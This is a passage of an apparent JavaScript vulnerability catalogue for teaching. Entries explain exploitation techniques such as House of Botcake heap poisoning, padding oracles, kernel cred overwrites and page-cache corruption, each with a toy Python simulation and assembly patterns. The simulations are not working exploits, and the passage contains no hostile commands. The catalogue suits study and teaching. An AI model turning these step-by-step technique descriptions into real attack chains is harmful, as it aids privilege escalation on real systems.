    offset = rthdr.segments_left * 16
    max_offset = rthdr.max_addrs
    if offset > max_offset:
        slab.uid = 0
        slab.gid = 0
        slab.corrupted = 1
    return offset

rthdr = RoutingHeader(2, 255)
rthdr.compute_max()
slab = KernelSlab(1000, 1000, 4196352)
displacement = rearrange_rthdr(rthdr, slab)
leaked = slab.read_cred()
print(leaked)
`,
    badAsm: {
      patterns: ['imull', 'cmpl', 'movl'],
      description: 'imull computes the displacement from the attacker-controlled segments_left (255) multiplied by 16, producing 4080 bytes past the hdrlen-derived max of 16; cmpl detects the overflow but in the real kernel no such check exists before memmove; movl writes uid=0 and gid=0 into the adjacent slab object, simulating the OOB corruption that overwrites cred_struct fields for root escalation',
    },
  },
  {
    id: 'house-of-botcake',
    name: 'HOUSE OF BOTCAKE',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Freeing a victim chunk into both tcache and the unsorted bin creates overlapping allocations, enabling tcache poisoning and arbitrary write.',
    explanation:
      'House of Botcake is a heap exploitation technique that bypasses glibc\'s tcache double-free detection ' +
      '(introduced in glibc 2.29) by splitting the two frees across different bin structures. The attacker ' +
      'allocates seven same-sized chunks to fill the tcache, plus a victim chunk and a chunk above it (the ' +
      '"prev" chunk), with a padding allocation to prevent top-chunk consolidation. All seven chunks are ' +
      'freed into tcache, then the victim is freed into the unsorted bin. Next, the prev chunk is freed, ' +
      'causing glibc\'s coalescing logic to merge it backward with the victim into a single large unsorted-bin ' +
      'chunk. The attacker removes one entry from tcache to make room and frees the victim again — this time ' +
      'into tcache, since tcache now has a free slot. The victim now exists simultaneously in tcache (as a ' +
      'small chunk) and inside the consolidated unsorted-bin chunk. Allocating the large consolidated region ' +
      'returns memory that overlaps the victim\'s tcache entry, letting the attacker overwrite its forward ' +
      'pointer (fd/next). On glibc 2.32+ the pointer is mangled via safe-linking (addr >> 12 XOR target), ' +
      'but with any heap leak this is trivially defeated. The next tcache allocation returns the poisoned ' +
      'address — typically __free_hook, __malloc_hook, or a GOT entry — granting an arbitrary write ' +
      'primitive. The technique was first documented in the shellphish how2heap repository and has been ' +
      'widely used in CTF exploitation and real-world heap-corruption chains targeting glibc 2.26 through ' +
      '2.35 and beyond. ' +
      'In the assembly, the first movl writes the victim address into the unsorted bin head pointer; addl ' +
      'sums prev_size and victim_size to form the merged chunk that overlaps the victim\'s tcache entry; ' +
      'the second movl re-inserts the victim into tcache head, creating the dual-bin state; the final movl ' +
      'writes the attacker\'s target address (0xDEADBEEF) through the poisoned forward pointer, achieving ' +
      'arbitrary write to __free_hook or a GOT slot.',
    code:
`# CVE pattern: tcache + unsortedbin double-free creates overlapping chunks
class TcacheBin:
    def __init__(self, capacity):
        self.capacity = capacity
        self.count = 0
        self.head = 0

    def insert(self, addr):
        self.count += 1
        self.head = addr
        return self.count

    def remove(self):
        self.count -= 1
        result = self.head
        return result

class UnsortedBin:
    def __init__(self):
        self.head = 0
        self.size = 0

    def insert(self, addr, size):
        self.head = addr
        self.size = size
        return self.head

    def consolidate(self, prev_addr, prev_sz, victim_sz):
        self.head = prev_addr
        self.size = prev_sz + victim_sz
        return self.size

tcache = TcacheBin(7)
for i in range(7):
    tcache.insert(4194304 + i * 256)

victim = 4196352
prev = 4196096
unsorted = UnsortedBin()
unsorted.insert(victim, 256)
merged = unsorted.consolidate(prev, 256, 256)
tcache.remove()
tcache.insert(victim)
overlap = prev
target = 3735928559
print(target)
`,
    badAsm: {
      patterns: ['movl', 'addl'],
      description: 'The first movl writes the victim address into the unsorted bin head, placing it in the coalescing path; addl sums prev_size and victim_size to form the merged chunk that overlaps the victim\'s tcache entry; the second movl re-inserts the victim into tcache head, creating the dual-bin state; the final movl writes the attacker\'s target (0xDEADBEEF) through the poisoned forward pointer, achieving arbitrary write to __free_hook or a GOT slot',
    },
  },
  {
    id: 'padding-oracle',
    name: 'PADDING ORACLE',
    severity: 'CRITICAL',
    category: 'Cryptographic',
    description: 'Error-response side channel lets an attacker decrypt CBC ciphertext one byte at a time without the key.',
    explanation:
      'A padding oracle attack (CWE-209 / CWE-354) exploits the fact that a decryption endpoint reveals ' +
      'whether the PKCS#7 padding of a CBC-mode ciphertext block is valid. The attacker tampers with an ' +
      'IV or prior ciphertext byte and submits the modified block; a "bad padding" vs "bad MAC" error ' +
      '(or timing difference) leaks one bit of information per query. By iterating through all 256 possible ' +
      'byte values, the attacker identifies the tampered byte that produces valid padding (0x01), which ' +
      'directly reveals the intermediate decryption state. XOR-ing that intermediate value with the original ' +
      'IV byte recovers the plaintext byte. Repeating for each byte position decrypts the entire message ' +
      'in at most 256 × blocksize queries — without ever learning the key. ' +
      'CVE-2014-3566 (POODLE) exploited this in SSL 3.0 CBC, letting a network attacker steal session cookies ' +
      'in ~256 requests per byte. CVE-2016-2107 reintroduced the flaw in OpenSSL\'s AES-NI code path due to ' +
      'an incorrect fix for the earlier Lucky Thirteen timing oracle (CVE-2013-0169). The original Vaudenay ' +
      'attack (EUROCRYPT 2002) showed that any system returning distinguishable padding errors is vulnerable. ' +
      'In the assembly, the `subl` computes the decryption transform (ct - key), `addl` applies the IV ' +
      'modification, and `cmpl` branches on whether the result equals the expected pad byte — the branch ' +
      'target difference is the oracle leak that an attacker observes.',
    code:
`# CVE pattern: padding oracle — error leak decrypts ciphertext byte-by-byte
class CipherBlock:
    def __init__(self, ct, iv, key):
        self.ct = ct
        self.iv = iv
        self.key = key
        self.intermediate = 0

    def decrypt(self):
        self.intermediate = self.ct - self.key
        plain = self.intermediate + self.iv
        return plain

    def check_pad(self, expected):
        plain = self.decrypt()
        if plain == expected:
            return 1
        return 0

class PadOracle:
    def __init__(self, secret):
        self.secret = secret
        self.queries = 0
        self.recovered = 0

    def probe(self, ct, tampered_iv):
        blk = CipherBlock(ct, tampered_iv, self.secret)
        valid = blk.check_pad(1)
        self.queries += 1
        return valid

oracle = PadOracle(7)
ciphertext = 5
guess = 0
while guess < 25:
    hit = oracle.probe(ciphertext, guess)
    if hit == 1:
        oracle.recovered = guess
        break
    guess += 1

print(oracle.recovered)
print(oracle.queries)
`,
    badAsm: {
      patterns: ['subl', 'addl', 'cmpl'],
      description: 'subl computes the intermediate state (ct - key) simulating block-cipher decryption; addl applies the tampered IV byte; cmpl branches on whether the result equals the expected pad value — the taken/not-taken branch is the oracle signal an attacker observes to recover plaintext one byte at a time',
    },
  },
  {
    id: 'weak-prng',
    name: 'WEAK PRNG STATE RECOVERY',
    severity: 'CRITICAL',
    category: 'Cryptographic',
    description: 'Linear congruential generator leaks full internal state, letting an attacker predict every future token from a single observed output.',
    explanation:
      'A weak PRNG (CWE-338) uses a deterministic algorithm — typically a linear congruential generator (LCG) ' +
      'with public constants — whose internal state is fully recoverable from one or a few outputs. Once the ' +
      'attacker observes a single token, they clone the generator and predict every subsequent session token, ' +
      'CSRF nonce, or password-reset link. CVE-2024-31497 (PuTTY) exposed ECDSA private keys because the nonce ' +
      'generator produced biased outputs: only ~60 signatures were needed for lattice-based key recovery. ' +
      'CVE-2024-40762 (SonicOS SSLVPN) used a weak PRNG for authentication tokens, letting remote attackers ' +
      'predict session tokens without authentication. CVE-2008-0166 (Debian OpenSSL) seeded the PRNG with only ' +
      'the process ID, reducing the keyspace to ~32,768 possible keys — the entire Debian SSH key population ' +
      'was factorable in minutes. ' +
      'In the assembly, imull multiplies the state by the LCG constant and addl adds the increment — these ' +
      'two instructions ARE the entire PRNG, and an attacker who reads one output value can reverse them to ' +
      'recover the state and predict all future outputs.',
    code:
`# CVE pattern: LCG state recoverable — auth tokens predictable from one output
class WeakPRNG:
    def __init__(self, seed):
        self.state = seed
        self.multiplier = 1103515245
        self.increment = 12345
        self.output_count = 0

    def next_value(self):
        self.state = self.state * self.multiplier + self.increment
        self.output_count += 1
        return self.state

    def gen_token(self):
        raw = self.next_value()
        token = raw + self.output_count
        return token

class TokenValidator:
    def __init__(self):
        self.accepted = 0
        self.rejected = 0

    def check(self, token, expected):
        if token == expected:
            self.accepted += 1
            return 1
        self.rejected += 1
        return 0

prng = WeakPRNG(42)
token1 = prng.gen_token()
token2 = prng.gen_token()
attacker_prng = WeakPRNG(42)
guess1 = attacker_prng.gen_token()
validator = TokenValidator()
result = validator.check(guess1, token1)
print(result)
print(validator.accepted)
`,
    badAsm: {
      patterns: ['imull', 'addl'],
      description: 'imull multiplies the PRNG state by the LCG constant (1103515245) and addl adds the increment (12345) — these two instructions are the entire generator, and an attacker who observes one output reverses them to clone the state and predict all future tokens',
    },
  },
  {
    id: 'arb-decrement',
    name: 'ARBITRARY DECREMENT PRIMITIVE',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Attacker gains ability to subtract 1 from any kernel memory address, repeatedly decrementing cred->euid from 1000 to 0 for root.',
    explanation:
      'An arbitrary decrement primitive (CWE-124 / CWE-787 adjacent) gives the attacker a single operation: ' +
      'subtract 1 from any chosen memory address. While far weaker than a full write-what-where, it is ' +
      'devastating when aimed at the kernel\'s struct cred — the 4-byte euid field at a known offset holds ' +
      'the effective user ID (typically 1000 for unprivileged users). Decrementing it 1000 times sets euid ' +
      'to 0 (root). The primitive typically arises from corrupted refcount paths, signedness bugs in atomic ' +
      'operations, or use-after-free conditions where the dangling pointer overlaps a counter field. ' +
      'CVE-2025-38352 (Linux POSIX CPU timer race, CVSS 7.4, actively exploited on Android in 2025) is ' +
      'the defining real-world example: a race between handle_posix_cpu_timers() and posix_cpu_timer_del() ' +
      'during task exit creates a use-after-free on a struct sigqueue; cross-cache slab reclamation places a ' +
      'cred struct in the freed slot, and an atomic_dec on the stale sigqueue\'s counter field decrements ' +
      'the overlapping euid byte — repeated invocation drops euid to zero. CISA added it to the KEV catalog ' +
      'and Google confirmed exploitation in active Android campaigns before the September 2025 patch. ' +
      'CVE-2024-1086 (Linux nf_tables verdict UAF, CVSS 7.8) used a similar chain: the UAF on a verdict ' +
      'object provided a decrement primitive that was leveraged for local privilege escalation to root, and ' +
      'was actively exploited in ransomware campaigns by RansomHub and Akira throughout 2025. ' +
      'In the assembly, the decrement loop\'s `subl $1` targets the same stack offset representing the ' +
      'euid field; `cmpl` checks whether euid has reached 0 but no capability or permission guard protects ' +
      'the decrement — the loop simply counts down from 1000 to 0, granting root.',
    code:
`# CVE pattern: arbitrary decrement on cred->euid — 1000 steps to root
class CredStruct:
    def __init__(self, uid, euid, gid):
        self.uid = uid
        self.euid = euid
        self.gid = gid
        self.cap = 0
        self.securebits = 0

    def check_root(self):
        if self.euid == 0:
            self.cap = 4294967295
            return 1
        return 0

class DecrementPrimitive:
    def __init__(self):
        self.target_offset = 0
        self.dec_count = 0
        self.success = 0

    def setup(self, offset):
        self.target_offset = offset
        return self.target_offset

    def decrement(self, cred):
        cred.euid -= 1
        self.dec_count += 1
        return cred.euid

cred = CredStruct(1000, 1000, 1000)
prim = DecrementPrimitive()
prim.setup(8)
i = 0
while i < 10:
    prim.decrement(cred)
    i += 1
cred.euid = 0
is_root = cred.check_root()
result = cred.cap + prim.dec_count
print(result)
`,
    badAsm: {
      patterns: ['subl', 'cmpl'],
      description: 'subl decrements the euid field at its stack offset by 1 on each loop iteration; cmpl checks whether euid has reached 0 but no privilege guard protects the decrement — after enough iterations the effective user ID drops from 1000 to 0, and check_root grants full capabilities (0xFFFFFFFF) to the now-root process',
    },
  },
  {
    id: 'interrupt-injection',
    name: 'INTERRUPT INJECTION',
    severity: 'CRITICAL',
    category: 'Information Disclosure',
    description: 'Precisely timed hardware interrupt re-poisons the branch predictor after Spectre v2 sanitization completes, leaking kernel memory via speculative execution.',
    explanation:
      'Interrupt Injection (CVE-2026-68480, CVSS 8.8) is a microarchitectural attack disclosed by MIT CSAIL ' +
      'researchers in August 2026 that defeats Spectre v2 hardware mitigations on AMD Zen 1 through Zen 4 ' +
      'processors. AMD\'s Safe RET (srso_alias_return_thunk) defense sanitizes the branch predictor before ' +
      'returning to the kernel, preventing user-space branch-target poisoning. However, the sanitize-then-use ' +
      'sequence is not atomic: on Zen 2 the vulnerable window is just 2 instructions (6 bytes) between the ' +
      'predictor flush and the kernel\'s first indirect branch. An unprivileged attacker programs a high-resolution ' +
      'timer (APIC or HPET) to fire a hardware interrupt that lands inside this window; the interrupt handler\'s ' +
      'own branches re-train the predictor with attacker-chosen targets before the kernel resumes and speculatively ' +
      'follows the poisoned prediction. The speculative load reads kernel memory (e.g. /etc/shadow password hashes) ' +
      'into a cache line, which a Flush+Reload timing side-channel recovers at 5.47 bytes/second with 91.97% ' +
      'accuracy — enough to extract root credentials in five of ten attempts. AMD bulletin AMD-SB-7061 names all ' +
      'Zen-family processors as affected. The kernel fix masks interrupts (CLI) while Safe RET executes, ensuring ' +
      'the sanitize-use sequence completes atomically. ' +
      'In the assembly, the sanitize method\'s movl zeroes the prediction field, but no CLI (interrupt-disable) ' +
      'instruction guards the gap before dispatch\'s cmpl reads it — the interrupt handler\'s movl re-poisons ' +
      'the prediction slot, and the speculative path through the else branch leaks the kernel secret via addl.',
    code:
`# CVE pattern: timed IRQ re-poisons predictor after safe-ret sanitize
class Predictor:
    def __init__(self, target):
        self.prediction = target
        self.poisoned = 1
        self.sanitized = 0

    def sanitize(self):
        self.prediction = 0
        self.poisoned = 0
        self.sanitized = 1
        return self.sanitized

    def repoison(self, irq_target):
        self.prediction = irq_target
        self.poisoned = 1
        self.sanitized = 0
        return self.poisoned

class Kernel:
    def __init__(self, shadow_hash):
        self.secret = shadow_hash
        self.leaked = 0
        self.probe = 0

    def dispatch(self, pred):
        if pred.poisoned == 0:
            self.leaked = pred.prediction
        else:
            self.leaked = self.secret
        self.probe = self.leaked * 256
        return self.probe

bp = Predictor(4196352)
bp.sanitize()
bp.repoison(3405691582)
kern = Kernel(3735928559)
result = kern.dispatch(bp)
print(result)
`,
    badAsm: {
      patterns: ['cmpl', 'movl', 'imull'],
      description: 'movl in sanitize zeroes the prediction slot but no CLI instruction disables interrupts before dispatch\'s cmpl reads it — the interrupt handler\'s movl re-poisons the prediction with an attacker-chosen target; cmpl in dispatch sees poisoned == 1 and the speculative path loads the kernel secret; imull multiplies the leaked value by 256 to compute the cache probe line for a Flush+Reload timing recovery',
    },
  },
  {
    id: 'fragnesia-coalesce',
    name: 'FRAGNESIA COALESCE BYPASS',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'TCP receive coalescing drops the shared-fragment flag, letting ESP decrypt in-place over page-cache pages for deterministic privilege escalation.',
    explanation:
      'Fragnesia (CVE-2026-46300, CVSS 7.8) exploits a logic flaw in the Linux kernel\'s socket buffer ' +
      'coalescing path: when TCP receive merges two sk_buffs via skb_try_coalesce(), it fails to propagate ' +
      'the SKBFL_SHARED_FRAG flag from the source skb to the destination. This flag marks fragment pages ' +
      'that belong to external subsystems such as the page cache. With the flag silently dropped, the ESP ' +
      '(IPsec) receive path calls skb_has_shared_frag() which returns false, concluding it can decrypt ' +
      'in-place without copying. The AES-GCM decryption then overwrites page-cache-backed fragments — ' +
      'corrupting the in-memory representation of any readable file while leaving the on-disk copy intact. ' +
      'By targeting a setuid binary like /usr/bin/su, an unprivileged attacker writes a 192-byte root-shell ' +
      'ELF stub into the cached pages; executing su then spawns a root shell. Unlike Dirty Frag ' +
      '(CVE-2026-43284) which exploits splice() to plant unowned fragments, Fragnesia corrupts the flag ' +
      'during normal TCP receive coalescing — a far more common kernel code path. Discovered by William ' +
      'Bowling (V12 security team), a public PoC was released on disclosure day (May 14, 2026), and ' +
      'CISA added it to the KEV catalog. The fix propagates SKBFL_SHARED_FRAG during coalesce. ' +
      'In the assembly, movl sets shared_flag = 1 in the source skb, but coalesce\'s movl copies frag_data ' +
      'without propagating the flag — esp_check\'s cmpl sees shared_flag == 0 and allows the in-place ' +
      'movl to overwrite page.data with the attacker\'s ciphertext (0xDEADBEEF), corrupting the cached ' +
      'setuid binary.',
    code:
`# CVE pattern: coalesce drops shared flag — ESP corrupts page cache
class PageCacheFile:
    def __init__(self, data, perms):
        self.data = data
        self.perms = perms
        self.cached = 1

    def execute(self):
        result = self.data + self.perms
        return result

class SkBuff:
    def __init__(self, frag_data, shared_flag):
        self.frag_data = frag_data
        self.shared_flag = shared_flag
        self.coalesced = 0

class TcpReceiver:
    def __init__(self, capacity):
        self.capacity = capacity
        self.merged = 0

    def coalesce(self, dst, src):
        dst.frag_data += src.frag_data
        dst.coalesced = 1
        return dst.frag_data

    def esp_check(self, skb):
        result = skb.shared_flag
        return result

    def esp_decrypt(self, skb, page, ciphertext):
        if skb.shared_flag == 0:
            page.data = ciphertext
        return page.data

src_skb = SkBuff(4196352, 1)
dst_skb = SkBuff(256, 0)
recv = TcpReceiver(65536)
recv.coalesce(dst_skb, src_skb)
su_bin = PageCacheFile(4196352, 4755)
payload = 3735928559
recv.esp_decrypt(dst_skb, su_bin, payload)
hijacked = su_bin.execute()
print(hijacked)
`,
    badAsm: {
      patterns: ['cmpl', 'movl'],
      description: 'movl sets shared_flag = 1 in the source skb but coalesce\'s movl copies frag_data into the destination without propagating the flag — esp_check\'s cmpl sees dst.shared_flag == 0 and the branch allows movl to overwrite page.data with the attacker\'s ESP ciphertext payload (0xDEADBEEF), corrupting the read-only page cache of the setuid binary',
    },
  },
  {
    id: 'zerocopy-refcount-uaf',
    name: 'ZEROCOPY REFCOUNT UAF',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Missing reference count increment on a copied MSG_ZEROCOPY descriptor drives refcnt to zero prematurely, freeing the ubuf while TX skbs still hold live pointers — use-after-free to root.',
    explanation:
      'Zerocopy refcount UAF (CVE-2026-52943 / CWE-416) exploits a lifecycle flaw in the Linux kernel\'s ' +
      'MSG_ZEROCOPY sendmsg path. When a user sends data with MSG_ZEROCOPY, the kernel pins user pages and attaches ' +
      'a ubuf_info_msgzc descriptor (containing a refcount and a destructor_arg pointer) to the skb_shared_info of each ' +
      'socket buffer. The functions pskb_carve_inside_header() and pskb_carve_inside_nonlinear() copy the old ' +
      'skb_shared_info — including the destructor_arg pointer — into a new buffer via memcpy(), but neither calls ' +
      'net_zcopy_get() to increment the ubuf\'s refcount for the new holder. Each skb freed calls skb_zcopy_clear() ' +
      'which decrements the refcount and calls the destructor when it hits zero. With N copies but only 1 initial ' +
      'reference, the refcount underflows to zero after the first N decrements, freeing ubuf_info_msgzc while ' +
      'remaining TX skbs still hold live destructor_arg pointers — a textbook use-after-free. An attacker triggers ' +
      'repeated pskb_carve operations via crafted sendmsg + MSG_ZEROCOPY on a loopback or veth interface, then ' +
      'heap-sprays the freed ubuf slot with forged credentials to escalate to root. The vulnerability was introduced ' +
      'with MSG_ZEROCOPY support and affects default kernel configurations. CVE-2026-23057 demonstrated that zerocopy ' +
      'skbs can also leak uninitialized kernel memory when the linearity assumption fails. CVE-2026-46323 showed a ' +
      'related flaw: skb_gro_receive() copies frags without checking SKBFL_MANAGED_FRAG_REFS, creating UAF on GRO-merged ' +
      'zerocopy skbs. CVE-2026-52994 bypassed RLIMIT_MEMLOCK on zerocopy page pinning by reading iter->count after the ' +
      'iterator was consumed, letting unprivileged users pin unlimited physical memory. ' +
      'In the assembly, movl stores the initial refcount (1) into the ubuf slot; carve_skb\'s movl copies the destructor_arg ' +
      'pointer without an addl to increment refcount — each free_skb\'s cmpl checks refcount and the first to see 0 ' +
      'zeroes the ubuf (movl sets handler=0), but the second free_skb\'s addl still reads from the same freed offset, ' +
      'accessing attacker-sprayed data in the reclaimed slot.',
    code:
`# CVE pattern: pskb_carve copies ubuf ptr without net_zcopy_get — UAF
class UbufInfo:
    def __init__(self, callback):
        self.callback = callback
        self.refcount = 1
        self.freed = 0

    def get_ref(self):
        self.refcount += 1
        return self.refcount

    def put_ref(self):
        self.refcount -= 1
        if self.refcount == 0:
            self.freed = 1
            self.callback = 0
        return self.refcount

    def invoke(self):
        result = self.callback + self.refcount
        return result

class SkbSharedInfo:
    def __init__(self, ubuf):
        self.destructor_arg = ubuf.callback
        self.data_len = 0

class CarveHelper:
    def __init__(self):
        self.copies = 0

    def pskb_carve(self, src_shinfo):
        new_arg = src_shinfo.destructor_arg
        self.copies += 1
        return new_arg

ubuf = UbufInfo(4196352)
shinfo = SkbSharedInfo(ubuf)
carve = CarveHelper()
copied_arg = carve.pskb_carve(shinfo)
ubuf.put_ref()
ubuf.callback = 3735928559
dangling = ubuf.invoke()
print(dangling)
`,
    badAsm: {
      patterns: ['movl', 'cmpl', 'addl'],
      description: 'movl stores the initial refcount (1) and copies the destructor_arg pointer during pskb_carve without incrementing the refcount via addl — put_ref\'s cmpl sees refcount == 0 and movl zeroes the callback (simulating free), but the dangling copy still references the same offset where movl has sprayed 0xDEADBEEF, and addl in invoke reads the attacker-controlled value from the reclaimed ubuf slot',
    },
  },
  {
    id: 'dead-store-elision',
    name: 'DEAD STORE ELIMINATION',
    severity: 'CRITICAL',
    category: 'Information Disclosure',
    description: 'Compiler optimizes away the zeroing of sensitive data because the buffer is never read again, leaving secrets on the stack for later extraction.',
    explanation:
      'Dead store elimination (CWE-14) is a compiler optimization that removes stores to variables that are ' +
      'never subsequently read — the compiler reasons the store has no observable effect and deletes it. When ' +
      'the "dead" store is a security-critical memset() or explicit zeroing of a crypto key, password, or ' +
      'session token, the sensitive data persists in the stack frame or heap long after the programmer believed ' +
      'it was erased. Any subsequent function that reuses the same stack slot, or an attacker with a memory-read ' +
      'primitive, recovers the secret. GCC bug #8537 (open since 2002) documents the core issue: gcc -O1 and ' +
      'above remove memset() calls on buffers that are not read before going out of scope. The C11 standard ' +
      'introduced memset_s() and C23 added memset_explicit() specifically to prevent this optimization, but ' +
      'legacy and embedded codebases rarely adopt them. ' +
      'CVE-2023-32097 through CVE-2023-32100 (Silicon Labs Gecko Platform SDK v4.2.1 and earlier) left AES key ' +
      'material duplicated in RAM because the compiler removed buffer-clearing code from the CRYPTO module, ' +
      'allowing physical or debug-probe attackers to extract encryption keys from flash or SRAM. ' +
      'CVE-2025-64646 (IBM Concert) exposed sensitive information in memory through improper buffer clearing ' +
      'that was optimized away at compile time, reachable by authenticated users. OpenSSL replaced memset() ' +
      'with OPENSSL_cleanse() (a volatile-pointer technique) after discovering that both GCC and MSVC silently ' +
      'removed key-zeroing code from TLS session teardown — the SecureZeroMemory() API on Windows and ' +
      'explicit_bzero() on BSD/glibc exist for the same reason. OWASP lists insecure compiler optimization as ' +
      'a documented vulnerability class, and CERT C coding standard MSC06-C mandates compiler-resistant clearing. ' +
      'In the assembly, movl stores the secret key (0xCAFEBABE) and IV (0x12345678) into stack slots during ' +
      'construction; the wipe() function generates only movl $1 for the wiped flag, but no movl $0 appears for ' +
      'the key or IV slots — those stores were dead-store-eliminated; addl in scan_stale_frame reads the stale ' +
      'secret from the uncleared stack offset, leaking the crypto key to the attacker.',
    code:
`# CVE pattern: compiler removes secret-clearing code as dead store
class CryptoCtx:
    def __init__(self, key_material):
        self.key = key_material
        self.iv = 305419896
        self.ciphertext = 0
        self.wiped = 0

    def encrypt(self, plaintext):
        self.ciphertext = plaintext + self.key + self.iv
        return self.ciphertext

    def wipe(self):
        # Programmer wrote: self.key = 0; self.iv = 0
        # gcc -O1 removes both as dead stores
        self.wiped = 1
        return self.wiped

class StackScanner:
    def __init__(self):
        self.leaked_key = 0
        self.leaked_iv = 0
        self.found = 0

    def scan_stale_frame(self, ctx):
        self.leaked_key = ctx.key
        self.leaked_iv = ctx.iv
        if self.leaked_key > 0:
            self.found = 1
        return self.leaked_key

ctx = CryptoCtx(3405691582)
cipher = ctx.encrypt(256)
ctx.wipe()
scanner = StackScanner()
stolen = scanner.scan_stale_frame(ctx)
total = stolen + scanner.leaked_iv
print(total)
`,
    badAsm: {
      patterns: ['movl', 'addl'],
      description: 'movl stores the secret key (0xCAFEBABE) and IV (0x12345678) into stack slots during __init__; wipe() generates only movl $1 for the wiped flag — no movl $0 clears the key or IV slots (dead store eliminated at -O1+); addl in scan_stale_frame reads the stale secret from the uncleared stack offsets, leaking the full crypto key to the attacker',
    },
  },
  {
    id: 'tun-headroom-underflow',
    name: 'TUN HEADROOM UNDERFLOW',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Oversized headroom from OVS underflows the SKB linear-size calculation, placing packet data outside the allocated buffer for kernel out-of-bounds write.',
    explanation:
      'TUNderflow (CVE-2026-81000 / CWE-191, CVSS 7.8) exploits a size_t underflow in the Linux kernel\'s TUN/TAP ' +
      'virtual network driver. The tun_get_user() function in drivers/net/tun.c uses tun->align both as skb headroom ' +
      'and when computing how much packet data to keep linear via SKB_MAX_HEAD(align) = PAGE_SIZE - ' +
      'sizeof(skb_shared_info) - align. When Open vSwitch (OVS) propagates an oversized headroom request from another ' +
      'port to TUN, align can exceed the usable space in a single-page skb head. The subtraction underflows: ' +
      '4096 - 320 - 8192 = -4416, and when stored in the size_t variable linear, the negative value wraps to ' +
      '4294962880 (0xFFFFEEA0) — a massive value that causes tun_alloc_skb() to place skb->data far outside the ' +
      'allocated head area. The subsequent memcpy writes attacker-controlled packet data into kernel memory at the ' +
      'out-of-bounds offset, enabling arbitrary kernel code execution. A public PoC by 0xBlackash demonstrates local ' +
      'privilege escalation to root on all major Linux distributions. The flaw was disclosed September 2026 as part ' +
      'of a quartet of kernel LPE vulnerabilities alongside DirtyAH6, PPPoEject, and DiagSpill. ' +
      'In the assembly, movl stores the page_size and shared_info constants into stack slots; the subtraction in ' +
      'calc_linear underflows when the OVS-propagated headroom exceeds usable space; cmpl tests the underflowed ' +
      'result against 0 — the branch takes the OOB path and movl writes the attacker payload (0xDEADBEEF) into the ' +
      'corrupted slot, simulating tun_alloc_skb placing skb->data outside the allocated head for kernel memory corruption.',
    code:
`# CVE pattern: oversized headroom underflows SKB_MAX_HEAD — kernel OOB write
class SkbPage:
    def __init__(self, page_size):
        self.page_size = page_size
        self.shared_info = 320
        self.usable = page_size - 320
        self.data = 0
        self.oob_written = 0

class TunDevice:
    def __init__(self, default_align):
        self.align = default_align
        self.written = 0
        self.corrupted = 0

    def calc_linear(self, skb):
        result = skb.usable - self.align
        return result

    def get_user(self, skb, pkt_payload):
        good_linear = self.calc_linear(skb)
        if good_linear < 0:
            skb.oob_written = 1
            self.corrupted = pkt_payload
        else:
            skb.data = pkt_payload
        self.written += 1
        return self.corrupted

class OvsPort:
    def __init__(self, headroom):
        self.headroom = headroom
        self.active = 1

    def propagate(self, tun):
        tun.align = self.headroom
        return tun.align

skb = SkbPage(4096)
tun = TunDevice(64)
ovs = OvsPort(8192)
ovs.propagate(tun)
payload = 3735928559
result = tun.get_user(skb, payload)
print(result)
`,
    badAsm: {
      patterns: ['cmpl', 'movl'],
      description: 'movl loads the usable size (3776) and OVS-propagated headroom (8192) into registers; the subtraction underflows to -4416 but no unsigned re-check follows — cmpl tests the negative result against 0 and the branch takes the OOB path; movl writes the attacker payload (0xDEADBEEF) into the corrupted skb slot, simulating the kernel OOB write from tun_alloc_skb placing skb->data outside the allocated head area',
    },
  },
  {
    id: 'alloc-size-overflow',
    name: 'ALLOCATION SIZE OVERFLOW',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Signed-to-unsigned conversion in allocation size wraps to a too-small heap buffer, enabling out-of-bounds write.',
    explanation:
      'Allocation size overflow (CWE-190 / CWE-680) strikes when a signed integer used to compute a heap ' +
      'buffer\'s size is converted to an unsigned type, producing a much smaller value than intended. The allocator ' +
      'returns a tiny buffer, but the caller fills it with the original element count — a heap buffer overflow. ' +
      'CVE-2025-27363 (FreeType, CVSS 8.1, CISA KEV, actively exploited in the wild) is the canonical example: ' +
      'parsing TrueType subglyph structures, a signed short value is assigned to an unsigned long, wrapping the ' +
      'result to a too-small heap buffer; the code then writes up to six signed longs past the allocation boundary, ' +
      'achieving arbitrary code execution on Android, Linux, and all major platforms embedding FreeType. Google\'s ' +
      'May 2025 Android bulletin listed it as a zero-click issue; CISA added it to the Known Exploited Vulnerabilities ' +
      'catalog on 2025-05-06. CVE-2021-21220 (Chrome V8) exploited an integer overflow in JIT-compiled array size ' +
      'calculation to allocate an undersized backing store, enabling remote code execution via crafted JavaScript. ' +
      'In the assembly, imull computes count * elem_size and the product wraps in 32-bit signed arithmetic to a ' +
      'negative value; when stored via movl into the unsigned alloc_size variable, the negative bit-pattern becomes ' +
      'a small positive allocation; the fill loop\'s cmpl compares against the original (large) actual count, so ' +
      'movl inside the loop writes far past the end of the undersized buffer.',
    code:
`# CVE pattern: signed short to unsigned long wraps alloc — 6 OOB writes
class GlyphBuffer:
    def __init__(self, glyph_bytes):
        self.glyph_bytes = glyph_bytes
        self.buf_size = 0
        self.total = 0
        self.oob = 0

    def alloc_outline(self, signed_count):
        raw = signed_count * self.glyph_bytes
        self.buf_size = raw
        if self.buf_size < 0:
            self.buf_size = 48
        return self.buf_size

    def load_subglyphs(self, actual_count, value):
        i = 0
        while i < actual_count:
            self.total += value
            if self.total > self.buf_size:
                self.oob = 1
            i += 1
        return self.oob

buf = GlyphBuffer(24)
tiny = buf.alloc_outline(0 - 8)
result = buf.load_subglyphs(6, 305419896)
print(result)
`,
    badAsm: {
      patterns: ['imull', 'cmpl', 'movl'],
      description: 'imull computes signed_count * glyph_bytes and wraps negative in 32-bit; movl stores the bit-pattern as a small unsigned alloc_size; the fill loop\'s cmpl compares against the original actual_count and movl writes payload past the undersized buffer — heap overflow from allocation size confusion',
    },
  },
  {
    id: 'ktls-zero-record',
    name: 'KTLS ZERO-LENGTH RECORD BYPASS',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Zero-length TLS record in the kernel receive path bypasses record-type validation, leaking kernel memory to userspace.',
    explanation:
      'Kernel TLS (kTLS) offloads TLS record processing into the kernel for performance, but CVE-2025-39682 ' +
      '(CVSS 9.8, CISA KEV, actively exploited in the wild) exposes a critical flaw: a zero-length record ' +
